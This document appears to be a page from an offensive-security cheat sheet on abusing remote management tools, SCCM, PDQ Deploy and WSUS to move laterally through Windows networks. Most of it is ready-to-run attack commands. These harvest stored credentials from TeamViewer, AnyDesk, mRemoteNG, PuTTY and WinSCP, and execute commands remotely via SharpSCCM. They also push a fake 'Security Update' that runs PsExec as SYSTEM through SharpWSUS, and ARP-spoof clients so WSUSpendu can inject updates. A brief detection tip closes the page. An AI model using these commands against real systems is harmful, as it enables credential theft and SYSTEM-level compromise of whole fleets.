# RMM, Software Deployment & WSUS Abuse

Beyond native Windows protocols, IT remote management (RMM), software deployment tools, and Windows Server Update Services (WSUS) often run as `SYSTEM` across large fleets and provide high-impact lateral movement paths.

---

## 1. Remote Management Tools (RMM)

```powershell
# Enumerate installed RMM tools, services, and tasks
Get-ItemProperty 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*' |
    Select-Object DisplayName, Publisher | Where-Object { $_.DisplayName -ne $null }
Get-Service | Where-Object {
    $_.DisplayName -match 'TeamViewer|AnyDesk|Kaseya|Datto|ConnectWise|SolarWinds|Manage Engine|ScreenConnect'
}
Get-ScheduledTask | Where-Object { $_.TaskPath -match 'RMM|Remote' }
```

```cmd
:: Common RMM & client credential locations
reg query HKLM\SOFTWARE\TeamViewer /v SecurityPasswordExported
reg query HKCU\SOFTWARE\TeamViewer
type "C:\ProgramData\AnyDesk\ad_svc.trace"
type "%APPDATA%\AnyDesk\ad.trace"
type "%APPDATA%\mRemoteNG\confCons.xml"
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s
reg query "HKCU\Software\Martin_Prikryl\WinSCP 2\Sessions" /s
```

```bash
# Decrypt mRemoteNG saved passwords
python3 mremoteng_decrypt.py -f confCons.xml
```

---

## 2. Software Deployment Tools

### SCCM / ConfigMgr

> For the complete SCCM/MECM attack lifecycle (`CRED-*`, `PXEThief`, `TAKEOVER-*`, Site DB, `AdminService`, `CMPivot`), see [SCCM / MECM Attacks](../ad/sccm.md).

```cmd
:: Locate SCCM server via DC/DNS and query with SharpSCCM
nltest /dsgetdc:<DOMAIN> /force
nslookup sccm.<DOMAIN>
SharpSCCM.exe local site-info
SharpSCCM.exe get devices
SharpSCCM.exe exec -d <TARGET_HOST> -r cmd
```

```powershell
# Check local SCCM client configuration
Get-WmiObject -Namespace root\ccm -ClassName SMS_Client
```

### PDQ Deploy & GPO

* **PDQ Deploy:** Deployment credentials/database typically reside at `C:\ProgramData\Admin Arsenal\PDQ Deploy\Database.db`. Console access allows deploying packages as `SYSTEM` across managed targets.
* **GPO Software / Task Deployment:** See [GPO Abuse](../ad/gpo-abuse.md).

---

## 3. WSUS Abuse

If WSUS uses **HTTP** instead of HTTPS, a network MITM attacker can inject fake updates (`WSUSpendu`). With **WSUS server admin**, `SharpWSUS` can approve updates directly. Because WSUS only executes **Microsoft-signed binaries**, payloads typically invoke Microsoft-signed `PsExec64.exe` as `SYSTEM`.

### Identify WSUS Configuration

```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUStatusServer
```

```powershell
Get-ItemProperty -Path 'HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate' | Select-Object WUServer, WUStatusServer
```

### `SharpWSUS` (WSUS Server Admin)

```cmd
:: 1. Check WSUS server status and targets
SharpWSUS.exe check /payload:PsExec64.exe /args:"-accepteula -s -d cmd.exe /c '<COMMAND>'"

:: 2. Create & approve update using Microsoft-signed PsExec64.exe
SharpWSUS.exe create /payload:"PsExec64.exe" /args:"-accepteula -s -d cmd.exe /c '<COMMAND>'" /title:"Security Update" /targetmachine:<TARGET_HOST>
SharpWSUS.exe approve /updateid:<UPDATE_GUID> /computername:<TARGET_HOST>

:: 3. Check status & clean up afterward
SharpWSUS.exe check /updateid:<UPDATE_GUID> /computername:<TARGET_HOST>
SharpWSUS.exe delete /updateid:<UPDATE_GUID>
```

### `WSUSpendu` (HTTP MITM)

```bash
# ARP spoof between victim and HTTP WSUS server (authorized lab/MITM only)
arpspoof -i <INTERFACE> -t <VICTIM_IP> <WSUS_SERVER_IP> &
arpspoof -i <INTERFACE> -t <WSUS_SERVER_IP> <VICTIM_IP> &
```

```powershell
.\WSUSpendu.ps1 -Inject -PayloadFile 'PsExec64.exe' -PayloadArgs '-accepteula -s -d cmd.exe /c <COMMAND>' -ComputerName '<TARGET_HOST>'
```

> **Detection:** Monitor Event ID `4688` for `wuauclt.exe` spawning child processes, Sigma alerts on `SharpWSUS` CLI flags, and enforce HTTPS + update signing on WSUS.
